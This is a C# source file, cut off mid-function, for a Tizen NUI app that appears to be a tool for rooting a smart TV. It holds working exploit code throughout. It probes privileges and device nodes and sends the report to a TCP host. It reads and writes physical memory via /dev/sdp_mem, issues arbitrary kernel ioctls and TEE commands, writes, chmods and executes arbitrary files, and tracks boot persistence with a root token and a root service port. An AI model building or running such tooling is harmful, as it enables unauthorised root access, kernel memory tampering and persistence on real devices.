using System;
using System.IO;
using System.Net;
using System.Runtime.InteropServices;
using System.Net.Sockets;
using System.Text;
using System.Threading;
using Tizen.NUI;
using Tizen.NUI.BaseComponents;

partial class ProbeApp : NUIApplication {
    [DllImport("libc", SetLastError = true)] static extern int open(string path, int flags);
    [DllImport("libc", SetLastError = true)] static extern int close(int fd);
    [DllImport("libc", EntryPoint = "lseek64", SetLastError = true)] static extern long lseek64(int fd, long offset, int whence);
    [DllImport("libc", SetLastError = true)] static extern int clock_gettime(int clk_id, IntPtr tp);
    [DllImport("libc", SetLastError = true)] static extern IntPtr read(int fd, IntPtr buf, UIntPtr count);
    [DllImport("libc", EntryPoint = "pread64", SetLastError = true)] static extern IntPtr pread64(int fd, IntPtr buf, UIntPtr count, long offset);
    [DllImport("libc", EntryPoint = "syscall", CallingConvention = CallingConvention.Cdecl, SetLastError = true)]
    static extern IntPtr SyscallStatx(int number, int dirfd, IntPtr pathname, int flags, uint mask, IntPtr statxbuf);
    [DllImport("libc", EntryPoint = "syscall", CallingConvention = CallingConvention.Cdecl, SetLastError = true)]
    static extern IntPtr SyscallSyslog(int number, int type, IntPtr bufp, int len);
    [DllImport("libc", SetLastError = true)] static extern int ioctl(int fd, uint request, IntPtr arg);
    [DllImport("libteec.so", CallingConvention = CallingConvention.Cdecl)] static extern uint TEEC_InitializeContext(IntPtr name, IntPtr ctx);
    [DllImport("libteec.so", CallingConvention = CallingConvention.Cdecl)] static extern void TEEC_FinalizeContext(IntPtr ctx);
    [DllImport("libteec.so", CallingConvention = CallingConvention.Cdecl)] static extern uint TEEC_AllocateSharedMemory(IntPtr ctx, IntPtr shm);
    [DllImport("libteec.so", CallingConvention = CallingConvention.Cdecl)] static extern void TEEC_ReleaseSharedMemory(IntPtr shm);
    [DllImport("libteec.so", CallingConvention = CallingConvention.Cdecl)] static extern uint TEEC_OpenSession(IntPtr ctx, IntPtr session, IntPtr uuid, uint loginMethod, IntPtr connectionData, IntPtr operation, IntPtr returnOrigin);
    [DllImport("libteec.so", CallingConvention = CallingConvention.Cdecl)] static extern void TEEC_CloseSession(IntPtr session);
    [DllImport("libteec.so", CallingConvention = CallingConvention.Cdecl)] static extern uint TEEC_InvokeCommand(IntPtr session, uint commandId, IntPtr operation, IntPtr returnOrigin);
    [DllImport("libc", EntryPoint = "syscall", CallingConvention = CallingConvention.Cdecl, SetLastError = true)]
    static extern IntPtr SyscallMmap2(int number, IntPtr address, UIntPtr length, int protection, int flags, int fileDescriptor, uint pageOffset);
    [DllImport("libc", SetLastError = true)] static extern int munmap(IntPtr address, UIntPtr length);
    [DllImport("libc", SetLastError = true)] static extern int fork();
    [DllImport("libc", SetLastError = true)] static extern int execve(string path, IntPtr argv, IntPtr envp);
    [DllImport("libc", SetLastError = true)] static extern int waitpid(int pid, out int status, int options);
    [DllImport("libc", EntryPoint = "_exit")] static extern void _ExitRaw(int status);
    [DllImport("libc", SetLastError = true)] static extern int chmod(string path, int mode);
    [DllImport("libc", SetLastError = true)] static extern int chown(string path, uint owner, uint group);
    [DllImport("libc")] static extern uint getuid();
    [DllImport("libc")] static extern uint geteuid();
    [DllImport("libc", CallingConvention = CallingConvention.Cdecl)] static extern void free(IntPtr ptr);
    [DllImport("libvconf.so.0", CallingConvention = CallingConvention.Cdecl, SetLastError = true)] static extern IntPtr vconf_get_str(string key);
    [DllImport("libvconf.so.0", CallingConvention = CallingConvention.Cdecl, SetLastError = true)] static extern int vconf_get_int(string key, out int value);
    [DllImport("libvconf.so.0", CallingConvention = CallingConvention.Cdecl, SetLastError = true)] static extern int vconf_set_str(string key, string value);
    [DllImport("libvconf.so.0", CallingConvention = CallingConvention.Cdecl, SetLastError = true)] static extern int vconf_set_int(string key, int value);
    [DllImport("libvconf.so.0", CallingConvention = CallingConvention.Cdecl, SetLastError = true)] static extern int vconf_unset(string key);
    [DllImport("libvconf.so.0", CallingConvention = CallingConvention.Cdecl)] static extern int vconf_get_ext_errno();
    [DllImport("libbuxton2.so.1", CallingConvention = CallingConvention.Cdecl)] static extern int buxton_open(out IntPtr client, IntPtr callback, IntPtr user_data);
    [DllImport("libbuxton2.so.1", CallingConvention = CallingConvention.Cdecl)] static extern IntPtr buxton_create_layer(string name);
    [DllImport("libbuxton2.so.1", CallingConvention = CallingConvention.Cdecl)] static extern IntPtr buxton_value_create_string(string value);
    [DllImport("libbuxton2.so.1", CallingConvention = CallingConvention.Cdecl)] static extern IntPtr buxton_value_create_int32(int value);
    [DllImport("libbuxton2.so.1", CallingConvention = CallingConvention.Cdecl)] static extern void buxton_value_free(IntPtr v);
    [DllImport("libbuxton2.so.1", CallingConvention = CallingConvention.Cdecl)] static extern void buxton_free_layer(IntPtr layer);
    [DllImport("libbuxton2.so.1", CallingConvention = CallingConvention.Cdecl)] static extern int buxton_close(IntPtr client);
    [DllImport("libbuxton2.so.1", CallingConvention = CallingConvention.Cdecl)] static extern int buxton_create_value_sync(IntPtr client, IntPtr layer, string key, string readPriv, string writePriv, IntPtr value);
    [DllImport("libc", SetLastError = true)] static extern int reboot(int howto);
    [DllImport("libc")] static extern void sync();
    static string ReadFileSafe(string path) {
        try {
            if (!File.Exists(path)) return "MISSING";
            return File.ReadAllText(path).Trim();
        } catch (Exception e) { return "ERR:" + e.GetType().Name + ":" + e.Message; }
    }
    static string TryOpen(string path) {
        try {
            using (var f = File.Open(path, FileMode.Open, FileAccess.ReadWrite, FileShare.ReadWrite)) {
                return "OPEN_OK";
            }
        } catch (Exception e) { return "OPEN_FAIL:" + e.GetType().Name + ":" + e.Message; }
    }
    static string TryReadOpen(string path) {
        try {
            using (var f = File.Open(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite)) {
                var buf = new byte[64];
                int n = f.Read(buf, 0, buf.Length);
                return "READ_OK n=" + n;
            }
        } catch (Exception e) { return "READ_FAIL:" + e.GetType().Name + ":" + e.Message; }
    }
    static string StatusLines() {
        try {
            var lines = File.ReadAllLines("/proc/self/status");
            var sb = new StringBuilder();
            foreach (var l in lines) {
                if (l.StartsWith("Uid:") || l.StartsWith("Gid:") || l.StartsWith("Cap") || l.StartsWith("NoNewPrivs:") || l.StartsWith("Seccomp:") || l.StartsWith("Name:")) {
                    sb.Append(l).Append("\n");
                }
            }
            return sb.ToString();
        } catch (Exception e) { return "ERR:" + e.Message; }
    }
    static string BuildReport() {
        var sb = new StringBuilder();
        sb.Append("PROBE_START\n");
        sb.Append("utc=" + DateTime.UtcNow.ToString("o") + "\n");
        sb.Append("proc_attr_current=" + ReadFileSafe("/proc/self/attr/current") + "\n");
        sb.Append("version=" + ReadFileSafe("/proc/version") + "\n");
        sb.Append("cmdline=" + ReadFileSafe("/proc/cmdline") + "\n");
        sb.Append("tizen_release=" + ReadFileSafe("/etc/tizen-release") + "\n");
        sb.Append("status:\n" + StatusLines());
        sb.Append("cwd=" + Environment.CurrentDirectory + "\n");
        sb.Append("fdet=" + TryOpen("/dev/sdp_pqe_fdet") + "\n");
        sb.Append("sdp_mem=" + TryOpen("/dev/sdp_mem") + "\n");
        sb.Append("sdp_pqe_dp=" + TryOpen("/dev/sdp_pqe_dp") + "\n");
        sb.Append("sdp_hwmem=" + TryOpen("/dev/sdp_hwmem") + "\n");
        sb.Append("ntksys=" + TryOpen("/dev/ntksys") + "\n");
        sb.Append("public_pem=" + TryReadOpen("/usr/share/sdbd/public.pem") + "\n");
        sb.Append("passwd_read=" + TryReadOpen("/etc/passwd") + "\n");
        sb.Append("PROBE_END\n");
        return sb.ToString();
    }
    static string SendTo(string host, int port, string report) {
        try {
            using (var c = new TcpClient()) {
                var ar = c.BeginConnect(host, port, null, null);
                if (!ar.AsyncWaitHandle.WaitOne(1000)) throw new TimeoutException("connect timeout");
                c.EndConnect(ar);
                var data = Encoding.UTF8.GetBytes(report);
                using (var s = c.GetStream()) { s.Write(data, 0, data.Length); s.Flush(); }
                return "OK";
            }
        } catch (Exception e) { return e.GetType().Name + ":" + e.Message; }
    }
    static string RunFdet(string[] fargs) {
        var oldOut = Console.Out;
        var oldErr = Console.Error;
        var sw = new StringWriter();
        var swErr = new StringWriter();
        Console.SetOut(sw);
        Console.SetError(swErr);
        int rc;
        try { rc = FdetProbe.Main(fargs); }
        catch (Exception e) { rc = -999; swErr.WriteLine(e.ToString()); }
        finally { Console.SetOut(oldOut); Console.SetError(oldErr); }
        return "FDET " + string.Join(" ", fargs) + " rc=" + rc + "\n" + sw.ToString() + swErr.ToString();
    }
    static string SysRead(string path, int max) {
        int fd = open(path, 0);
        if (fd < 0) return "OPEN_FAIL errno=" + Marshal.GetLastWin32Error() + "\n";
        try {
            if (max <= 0) max = 262144;
            if (max > 4194304) max = 4194304;
            var ms = new MemoryStream();
            IntPtr buf = Marshal.AllocHGlobal(65536);
            try {
                while (ms.Length < max) {
                    int want = (int)Math.Min(65536, max - ms.Length);
                    IntPtr n = read(fd, buf, new UIntPtr((uint)want));
                    long got = n.ToInt64();
                    if (got < 0) return "READ_FAIL errno=" + Marshal.GetLastWin32Error() + "\n";
                    if (got == 0) break;
                    var tmp = new byte[got];
                    Marshal.Copy(buf, tmp, 0, (int)got);
                    ms.Write(tmp, 0, tmp.Length);
                }
            } finally { Marshal.FreeHGlobal(buf); }
            return "OK " + Convert.ToBase64String(ms.ToArray()) + "\n";
        } finally { close(fd); }
    }
    static string StatxCmd(string path) {
        IntPtr p = Marshal.StringToHGlobalAnsi(path);
        IntPtr b = Marshal.AllocHGlobal(256);
        try {
            for (int i = 0; i < 256; i++) Marshal.WriteByte(b, i, 0);
            IntPtr r = SyscallStatx(397, -100, p, 0x100, 0x7ff, b);
            if (r.ToInt64() != 0) return "STATX_FAIL errno=" + Marshal.GetLastWin32Error() + "\n";
            uint mode = (uint)Marshal.ReadInt16(b, 28);
            uint uid = (uint)Marshal.ReadInt32(b, 20);
            uint gid = (uint)Marshal.ReadInt32(b, 24);
            ulong ino = (ulong)Marshal.ReadInt64(b, 32);
            ulong size = (ulong)Marshal.ReadInt64(b, 40);
            uint rdevMaj = (uint)Marshal.ReadInt32(b, 144);
            uint rdevMin = (uint)Marshal.ReadInt32(b, 148);
            uint devMaj = (uint)Marshal.ReadInt32(b, 152);
            uint devMin = (uint)Marshal.ReadInt32(b, 156);
            return String.Format("mode=0{0} uid={1} gid={2} ino={3} size={4} rdev={5}:{6} dev={7}:{8}\n",
                Convert.ToString(mode, 8), uid, gid, ino, size, rdevMaj, rdevMin, devMaj, devMin);
        } finally { Marshal.FreeHGlobal(p); Marshal.FreeHGlobal(b); }
    }
    static ulong ParseHex(string s) {
        if (s.StartsWith("0x", StringComparison.OrdinalIgnoreCase)) s = s.Substring(2);
        return Convert.ToUInt64(s, 16);
    }
    static string Mmap2OnlyCmd(string[] p) {
        string path = p[0];
        ulong addr = ParseHex(p[1]);
        ulong len = ParseHex(p[2]);
        int prot = p.Length > 3 ? Convert.ToInt32(p[3]) : 1;
        int flags = p.Length > 4 ? Convert.ToInt32(p[4]) : 1;
        int openFlags = p.Length > 5 ? Convert.ToInt32(p[5]) : 2;
        int fd = open(path, openFlags);
        if (fd < 0) return "open fail errno=" + Marshal.GetLastWin32Error() + "\n";
        try {
            uint pgoff = (uint)(addr >> 12);
            IntPtr map = SyscallMmap2(192, IntPtr.Zero, new UIntPtr(len), prot, flags, fd, pgoff);
            if (map == new IntPtr(-1)) return "mmap fail errno=" + Marshal.GetLastWin32Error() + "\n";
            munmap(map, new UIntPtr(len));
            return "mmap ok\n";
        } finally { close(fd); }
    }
    static string PreadCmd(string[] p) {
        string path = p[0];
        ulong off = ParseHex(p[1]);
        int len = (int)ParseHex(p[2]);
        int openFlags = p.Length > 3 ? Convert.ToInt32(p[3]) : 0;
        if (len > 4194304) len = 4194304;
        int fd = open(path, openFlags);
        if (fd < 0) return "open fail errno=" + Marshal.GetLastWin32Error() + "\n";
        try {
            IntPtr buf = Marshal.AllocHGlobal(len);
            try {
                IntPtr n = pread64(fd, buf, new UIntPtr((uint)len), (long)off);
                long got = n.ToInt64();
                if (got < 0) return "pread fail errno=" + Marshal.GetLastWin32Error() + "\n";
                var tmp = new byte[got];
                Marshal.Copy(buf, tmp, 0, (int)got);
                return "OK n=" + got + " " + Convert.ToBase64String(tmp) + "\n";
            } finally { Marshal.FreeHGlobal(buf); }
        } finally { close(fd); }
    }
    static string DmesgCmd(string[] p) {
        int len = p.Length > 0 ? Convert.ToInt32(p[0]) : 1048576;
        if (len > 4194304) len = 4194304;
        IntPtr buf = Marshal.AllocHGlobal(len);
        try {
            IntPtr n = SyscallSyslog(103, 3, buf, len);
            long got = n.ToInt64();
            if (got < 0) return "syslog fail errno=" + Marshal.GetLastWin32Error() + "\n";
            if (got > len) got = len;
            var tmp = new byte[got];
            Marshal.Copy(buf, tmp, 0, (int)got);
            return "OK " + Convert.ToBase64String(tmp) + "\n";
        } finally { Marshal.FreeHGlobal(buf); }
    }
    static string IoctlCmd(string[] p) {
        string path = p[0];
        uint req = unchecked((uint)ParseHex(p[1]));
        int argLen = p.Length > 2 ? (int)ParseHex(p[2]) : 0;
        byte[] inBytes = new byte[0];
        if (p.Length > 3 && p[3] != "-") inBytes = Convert.FromBase64String(p[3]);
        int openFlags = p.Length > 4 ? Convert.ToInt32(p[4]) : 2;
        if (argLen < 0 || argLen > 4194304) return "bad argLen\n";
        int fd = open(path, openFlags);
        if (fd < 0) return "open fail errno=" + Marshal.GetLastWin32Error() + "\n";
        IntPtr buf = IntPtr.Zero;
        try {
            if (argLen > 0) {
                buf = Marshal.AllocHGlobal(argLen);
                byte[] zeros = new byte[argLen];
                Marshal.Copy(zeros, 0, buf, argLen);
                if (inBytes.Length > 0) {
                    int n = Math.Min(inBytes.Length, argLen);
                    Marshal.Copy(inBytes, 0, buf, n);
                }
            }
            int rc = ioctl(fd, req, buf);
            int err = rc < 0 ? Marshal.GetLastWin32Error() : 0;
            var sb = new StringBuilder();
            sb.Append("rc=").Append(rc).Append(" errno=").Append(err).Append("\n");
            if (argLen > 0) {
                byte[] outBytes = new byte[argLen];
                Marshal.Copy(buf, outBytes, 0, argLen);
                sb.Append("OK ").Append(Convert.ToBase64String(outBytes)).Append("\n");
            }
            return sb.ToString();
        } finally {
            if (buf != IntPtr.Zero) Marshal.FreeHGlobal(buf);
            close(fd);
        }
    }
    static string TeecSwu3(string path) {
        byte[] enc = File.ReadAllBytes(path);
        if (enc.Length > 0x10000) return "input too large\n";
        IntPtr ctx = Marshal.AllocHGlobal(4);
        IntPtr session = Marshal.AllocHGlobal(4);
        IntPtr inShm = Marshal.AllocHGlobal(36);
        IntPtr outShm = Marshal.AllocHGlobal(36);
        IntPtr uuid = Marshal.AllocHGlobal(16);
        IntPtr op = Marshal.AllocHGlobal(60);
        IntPtr origin = Marshal.AllocHGlobal(4);
        bool ctxInit = false, opened = false, inAlloc = false, outAlloc = false;
        var sb = new StringBuilder();
        try {
            for (int i = 0; i < 4; i++) Marshal.WriteByte(ctx, i, 0);
            for (int i = 0; i < 4; i++) Marshal.WriteByte(session, i, 0);
            for (int i = 0; i < 36; i++) { Marshal.WriteByte(inShm, i, 0); Marshal.WriteByte(outShm, i, 0); }
            for (int i = 0; i < 16; i++) Marshal.WriteByte(uuid, i, 0);
            Marshal.WriteInt32(uuid, 0, 0x22222221);
            Marshal.WriteByte(uuid, 15, 1);
            for (int i = 0; i < 60; i++) Marshal.WriteByte(op, i, 0);
            for (int i = 0; i < 4; i++) Marshal.WriteByte(origin, i, 0);
            uint rc = TEEC_InitializeContext(IntPtr.Zero, ctx);
            sb.Append("init=").Append(rc).Append("\n");
            if (rc != 0) return sb.ToString();
            ctxInit = true;
            Marshal.WriteInt32(inShm, 4, 0x10000);
            Marshal.WriteInt32(inShm, 8, 3);
            rc = TEEC_AllocateSharedMemory(ctx, inShm);
            sb.Append("inAlloc=").Append(rc).Append("\n");
            if (rc != 0) return sb.ToString();
            inAlloc = true;
            Marshal.WriteInt32(outShm, 4, 0x10000);
            Marshal.WriteInt32(outShm, 8, 3);
            rc = TEEC_AllocateSharedMemory(ctx, outShm);
            sb.Append("outAlloc=").Append(rc).Append("\n");
            if (rc != 0) return sb.ToString();
            outAlloc = true;
            rc = TEEC_OpenSession(ctx, session, uuid, 0, IntPtr.Zero, IntPtr.Zero, origin);
            sb.Append("open=").Append(rc).Append(" origin=0x").Append(Marshal.ReadInt32(origin).ToString("x8")).Append("\n");
            if (rc != 0) return sb.ToString();
            opened = true;
            IntPtr inBuf = Marshal.ReadIntPtr(inShm, 0);
            IntPtr outBuf = Marshal.ReadIntPtr(outShm, 0);
            if (inBuf == IntPtr.Zero || outBuf == IntPtr.Zero) { sb.Append("null shm\n"); return sb.ToString(); }
            for (int i = 0; i < 0x10000; i++) Marshal.WriteByte(outBuf, i, 0);
            Marshal.Copy(enc, 0, inBuf, enc.Length);
            Marshal.WriteInt32(op, 4, 0x00030F0F);
            Marshal.WriteIntPtr(op, 8, inShm);
            Marshal.WriteInt32(op, 12, enc.Length);
            Marshal.WriteInt32(op, 16, 0);
            Marshal.WriteIntPtr(op, 20, outShm);
            Marshal.WriteInt32(op, 24, 0x10000);
            Marshal.WriteInt32(op, 28, 0);
            Marshal.WriteInt32(op, 32, 0);
            Marshal.WriteInt32(op, 36, 0);
            rc = TEEC_InvokeCommand(session, 3, op, origin);
            int sz = Marshal.ReadInt32(op, 36);
            sb.Append("invoke=").Append(rc).Append(" origin=0x").Append(Marshal.ReadInt32(origin).ToString("x8")).Append(" size=").Append(sz).Append("\n");
            if (rc == 0 && sz > 0 && sz <= 0x10000) {
                byte[] outb = new byte[sz];
                Marshal.Copy(outBuf, outb, 0, sz);
                sb.Append("OK ").Append(Convert.ToBase64String(outb)).Append("\n");
            }
            return sb.ToString();
        } finally {
            if (opened) TEEC_CloseSession(session);
            if (outAlloc) TEEC_ReleaseSharedMemory(outShm);
            if (inAlloc) TEEC_ReleaseSharedMemory(inShm);
            if (ctxInit) TEEC_FinalizeContext(ctx);
            Marshal.FreeHGlobal(ctx); Marshal.FreeHGlobal(session); Marshal.FreeHGlobal(inShm);
            Marshal.FreeHGlobal(outShm); Marshal.FreeHGlobal(uuid); Marshal.FreeHGlobal(op); Marshal.FreeHGlobal(origin);
        }
    }
    static IntPtr MapPhys(int fd, ulong pageAddr, ulong mapLen, out int err) {
        err = 0;
        IntPtr map = SyscallMmap2(192, IntPtr.Zero, new UIntPtr((uint)mapLen), 3, 1, fd, (uint)(pageAddr >> 12));
        if (map == new IntPtr(-1)) { err = Marshal.GetLastWin32Error(); return IntPtr.Zero; }
        return map;
    }
    static string MemWriteCmd(string[] p) {
        if (p.Length < 2) return "usage: memwrite <addrHex> <b64>\n";
        ulong addr = Convert.ToUInt64(p[0].StartsWith("0x") ? p[0].Substring(2) : p[0], 16);
        byte[] data = Convert.FromBase64String(p[1]);
        int fd = open("/dev/sdp_mem", 0x101002);
        if (fd < 0) return "open fail errno=" + Marshal.GetLastWin32Error() + "\n";
        ulong page = addr & ~0xfffUL;
        ulong delta = addr - page;
        ulong mapLen = ((delta + (ulong)data.Length + 0xfffUL) & ~0xfffUL);
        if (mapLen == 0) mapLen = 0x1000;
        int err; IntPtr map = MapPhys(fd, page, mapLen, out err);
        if (map == IntPtr.Zero) { close(fd); return "mmap fail errno=" + err + " page=0x" + page.ToString("x") + " len=0x" + mapLen.ToString("x") + "\n"; }
        try {
            Marshal.Copy(data, 0, IntPtr.Add(map, (int)delta), data.Length);
            munmap(map, new UIntPtr((uint)mapLen));
            return "OK wrote=" + data.Length + " addr=0x" + addr.ToString("x") + "\n";
        } finally { close(fd); }
    }
    static string MemReadCmd(string[] p) {
        if (p.Length < 2) return "usage: memread <addrHex> <lenHex>\n";
        ulong addr = Convert.ToUInt64(p[0].StartsWith("0x") ? p[0].Substring(2) : p[0], 16);
        int len = Convert.ToInt32(p[1].StartsWith("0x") ? p[1].Substring(2) : p[1], 16);
        if (len < 1 || len > 0x100000) return "bad len\n";
        int fd = open("/dev/sdp_mem", 0x101002);
        if (fd < 0) return "open fail errno=" + Marshal.GetLastWin32Error() + "\n";
        ulong page = addr & ~0xfffUL;
        ulong delta = addr - page;
        ulong mapLen = ((delta + (ulong)len + 0xfffUL) & ~0xfffUL);
        if (mapLen == 0) mapLen = 0x1000;
        int err; IntPtr map = MapPhys(fd, page, mapLen, out err);
        if (map == IntPtr.Zero) { close(fd); return "mmap fail errno=" + err + "\n"; }
        try {
            byte[] data = new byte[len];
            Marshal.Copy(IntPtr.Add(map, (int)delta), data, 0, len);
            munmap(map, new UIntPtr((uint)mapLen));
            return "OK " + Convert.ToBase64String(data) + "\n";
        } finally { close(fd); }
    }
    static string WriteFileCmd(string[] p) {
        if (p.Length < 2) return "usage: writefile <path> <b64>\n";
        byte[] data = Convert.FromBase64String(p[1]);
        string dir = System.IO.Path.GetDirectoryName(p[0]);
        if (!string.IsNullOrEmpty(dir)) Directory.CreateDirectory(dir);
        File.WriteAllBytes(p[0], data);
        return "OK wrote=" + data.Length + "\n";
    }
    static string ChmodCmd(string[] p) {
        if (p.Length < 2) return "usage: chmod <modeOctal> <path>\n";
        int mode = Convert.ToInt32(p[0], 8);
        int rc = chmod(p[1], mode);
        int err = rc < 0 ? Marshal.GetLastWin32Error() : 0;
        return "rc=" + rc + " errno=" + err + "\n";
    }
    static string ExecFileCmd(string[] p) {
        if (p.Length < 1) return "usage: execfile <path> [args...]\n";
        IntPtr argv = Marshal.AllocHGlobal(IntPtr.Size * (p.Length + 1));
        IntPtr envp = Marshal.AllocHGlobal(IntPtr.Size * 4);
        var allocs = new System.Collections.Generic.List<IntPtr>();
        try {
            for (int i = 0; i < p.Length; i++) {
                IntPtr s = Marshal.StringToHGlobalAnsi(p[i]); allocs.Add(s);
                Marshal.WriteIntPtr(argv, i * IntPtr.Size, s);
            }
            Marshal.WriteIntPtr(argv, p.Length * IntPtr.Size, IntPtr.Zero);
            string[] env = new[] { "PATH=/sbin:/usr/sbin:/bin:/usr/bin", "HOME=/home/owner", "TZ=UTC" };
            for (int i = 0; i < env.Length; i++) {
                IntPtr s = Marshal.StringToHGlobalAnsi(env[i]); allocs.Add(s);
                Marshal.WriteIntPtr(envp, i * IntPtr.Size, s);
            }
            Marshal.WriteIntPtr(envp, env.Length * IntPtr.Size, IntPtr.Zero);
            int pid = fork();
            if (pid < 0) return "fork fail errno=" + Marshal.GetLastWin32Error() + "\n";
            if (pid == 0) {
                execve(p[0], argv, envp);
                _ExitRaw(111);
            }
            int status;
            waitpid(pid, out status, 0);
            return "OK pid=" + pid + " status=" + status + "\n";
        } finally {
            foreach (var a in allocs) Marshal.FreeHGlobal(a);
            Marshal.FreeHGlobal(argv); Marshal.FreeHGlobal(envp);
        }
    }
    static string SociteExCmd(string[] p) {
        if (p.Length < 4) return "usage: socite_ex <id> <titleB64|-> <argB64|-> <outLenHex>\n";
        int id = int.Parse(p[0]);
        byte[] title = p[1] == "-" ? new byte[0] : Convert.FromBase64String(p[1]);
        byte[] arg = p[2] == "-" ? new byte[0] : Convert.FromBase64String(p[2]);
        int outLen = Convert.ToInt32(p[3], 16);
        if (outLen < 1 || outLen > 0x20000) return "bad outLen\n";
        IntPtr titleBuf = IntPtr.Zero, argBuf = IntPtr.Zero, outBuf = IntPtr.Zero, st = IntPtr.Zero;
        int fd = -1;
        try {
            if (title.Length > 0) {
                titleBuf = Marshal.AllocHGlobal(title.Length + 1);
                Marshal.Copy(title, 0, titleBuf, title.Length);
                Marshal.WriteByte(titleBuf, title.Length, 0);
            }
            argBuf = Marshal.AllocHGlobal(arg.Length + 1);
            if (arg.Length > 0) Marshal.Copy(arg, 0, argBuf, arg.Length);
            Marshal.WriteByte(argBuf, arg.Length, 0);
            outBuf = Marshal.AllocHGlobal(outLen);
            byte[] zeros = new byte[outLen];
            Marshal.Copy(zeros, 0, outBuf, outLen);
            st = Marshal.AllocHGlobal(24);
            Marshal.WriteInt32(st, 0, 0);
            Marshal.WriteInt32(st, 4, id);
            Marshal.WriteIntPtr(st, 8, titleBuf);
            Marshal.WriteIntPtr(st, 12, argBuf);
            Marshal.WriteInt32(st, 16, arg.Length);
            Marshal.WriteIntPtr(st, 20, outBuf);
            fd = open("/dev/socite", 2);
            if (fd < 0) return "open fail errno=" + Marshal.GetLastWin32Error() + "\n";
            int rc = ioctl(fd, 0xc0044f05, st);
            int err = rc < 0 ? Marshal.GetLastWin32Error() : 0;
            byte[] outBytes = new byte[outLen];
            Marshal.Copy(outBuf, outBytes, 0, outLen);
            return "rc=" + rc + " errno=" + err + " dir=" + Marshal.GetLastWin32Error() + "\nOK " + Convert.ToBase64String(outBytes) + "\n";
        } finally {
            if (fd >= 0) close(fd);
            if (st != IntPtr.Zero) Marshal.FreeHGlobal(st);
            if (outBuf != IntPtr.Zero) Marshal.FreeHGlobal(outBuf);
            if (argBuf != IntPtr.Zero) Marshal.FreeHGlobal(argBuf);
            if (titleBuf != IntPtr.Zero) Marshal.FreeHGlobal(titleBuf);
        }
    }
    const string BootDataDir = "/home/owner/apps_rw/org.tvroot1722.probe3/data";
    const string BootGuardPath = BootDataDir + "/boot_guard.txt";
    const string BootProofPath = BootDataDir + "/root_boot_proof.txt";
    const string BootLogPath = BootDataDir + "/persist_boot.log";
    const string BootTokenPath = BootDataDir + "/root_token.txt";
    const int RootServicePort = 45736;
    static int bootAttemptActive = 0;
    static void BootLog(string s) {
        try {
            Directory.CreateDirectory(BootDataDir);
            using (var fs = new FileStream(BootLogPath, FileMode.Append, FileAccess.Write, FileShare.Read)) {
                var b = Encoding.UTF8.GetBytes(DateTime.UtcNow.ToString("o") + " " + s + "\n");
                fs.Write(b, 0, b.Length);
                fs.Flush(true);
            }
        } catch { }
    }
    static void WriteAllTextFlush(string path, string text) {
        string dir = System.IO.Path.GetDirectoryName(path);
        if (!string.IsNullOrEmpty(dir)) Directory.CreateDirectory(dir);
        var b = Encoding.UTF8.GetBytes(text);
        using (var fs = new FileStream(path, FileMode.Create, FileAccess.Write, FileShare.Read)) {
            fs.Write(b, 0, b.Length);
            fs.Flush(true);
        }
    }
    static string ReadBootId() {
        try {
            string s = File.ReadAllText("/proc/sys/kernel/random/boot_id").Trim();
            return string.IsNullOrEmpty(s) ? "unknown" : s;
        } catch { return "unknown"; }
    }
    static void ReadGuard(out string state, out string savedBootId) {
        state = "";
        savedBootId = "";
        try {
            if (!File.Exists(BootGuardPath)) return;
            foreach (var raw in File.ReadAllLines(BootGuardPath)) {
                string ln = raw.Trim();
                if (ln.StartsWith("boot_id=")) savedBootId = ln.Substring(8).Trim();
                else if (ln.StartsWith("state=")) state = ln.Substring(6).Trim();
            }
        } catch (Exception e) {
            state = "readerr";
            BootLog("GUARD_READ_ERR " + e.GetType().Name + ":" + e.Message);
        }
    }
    static void WriteGuard(string state, string bootId) {
        WriteAllTextFlush(BootGuardPath, "boot_id=" + bootId + "\nstate=" + state + "\n");
    }
    static string BootStatusCmd() {
        try {
            string gs, gb;
            ReadGuard(out gs, out gb);
            if (string.IsNullOrEmpty(gs)) gs = "none";
            string cur = ReadBootId();
            bool tokenPresent = false;
            int tokenLen = 0;
            try {
                if (File.Exists(BootTokenPath)) {
                    string t = File.ReadAllText(BootTokenPath).Trim();
                    tokenLen = t.Length;
                    tokenPresent = t.Length >= 16;
                }
            } catch { }
            bool proofPresent = false;
            try { proofPresent = File.Exists(BootProofPath); } catch { }
            int active = Interlocked.CompareExchange(ref bootAttemptActive, 0, 0);
            return "BOOTSTATUS state=" + gs + " guard_boot_id=" + (string.IsNullOrEmpty(gb) ? "none" : gb)
                + " current_boot_id=" + cur + " token_present=" + (tokenPresent ? "true" : "false")
                + " token_len=" + tokenLen + " proof_present=" + (proofPresent ? "true" : "false")
                + " attempt_active=" + (active != 0 ? "true" : "false")
                + " uid=" + getuid() + " euid=" + geteuid() + "\n";
        } catch (Exception e) {
            return "ERR " + e.GetType().Name + ":" + e.Message + "\n";
        }
    }
    static string BootResetCmd() {
        try {
            if (File.Exists(BootGuardPath)) File.Delete(BootGuardPath);
            BootLog("BOOTRESET requested");
            return "RESET_OK\n";
        } catch (Exception e) {
            return "RESET_ERR " + e.GetType().Name + ":" + e.Message + "\n";
        }
    }
    static string BootTriggerCmd() {
        if (Interlocked.CompareExchange(ref bootAttemptActive, 1, 0) != 0) return "ALREADY_ACTIVE\n";
        try {
            if (File.Exists(BootGuardPath)) File.Delete(BootGuardPath);
        } catch (Exception e) {
            Interlocked.Exchange(ref bootAttemptActive, 0);
            BootLog("BOOTTRIGGER delete guard err " + e.GetType().Name + ":" + e.Message);
            return "TRIGGER_ERR " + e.GetType().Name + ":" + e.Message + "\n";
        }
        BootLog("BOOTTRIGGER manual requested");
        try {
            var t = new Thread(() => BootBootstrap(true));
            t.IsBackground = true;
            t.Start();
            return "TRIGGER_STARTED\n";
        } catch (Exception e) {
            Interlocked.Exchange(ref bootAttemptActive, 0);
            return "TRIGGER_ERR " + e.GetType().Name + ":" + e.Message + "\n";
        }
    }
    static string RootStatusLine(string bootId) {
        string caps = "unknown";
        try {
            string st = ReadFileSafe("/proc/thread-self/status");
            if (st.StartsWith("MISSING") || st.StartsWith("ERR:")) st = ReadFileSafe("/proc/self/status");
            foreach (string ln in st.Split('\n')) {
                if (ln.StartsWith("CapEff:")) { caps = ln.Substring(7).Trim(); break; }
            }
        } catch { }
        return "ROOTPONG uid=" + getuid() + " euid=" + geteuid() + " caps=" + caps + " boot_id=" + bootId + "\n";
    }
    static string ReadRootLine(Stream s) {
        var ms = new MemoryStream();
        var buf = new byte[4096];
        const int MaxLine = 8 * 1024 * 1024;
        while (true) {
            int n = s.Read(buf, 0, buf.Length);
            if (n <= 0) break;
            int nl = -1;
            for (int i = 0; i < n; i++) {
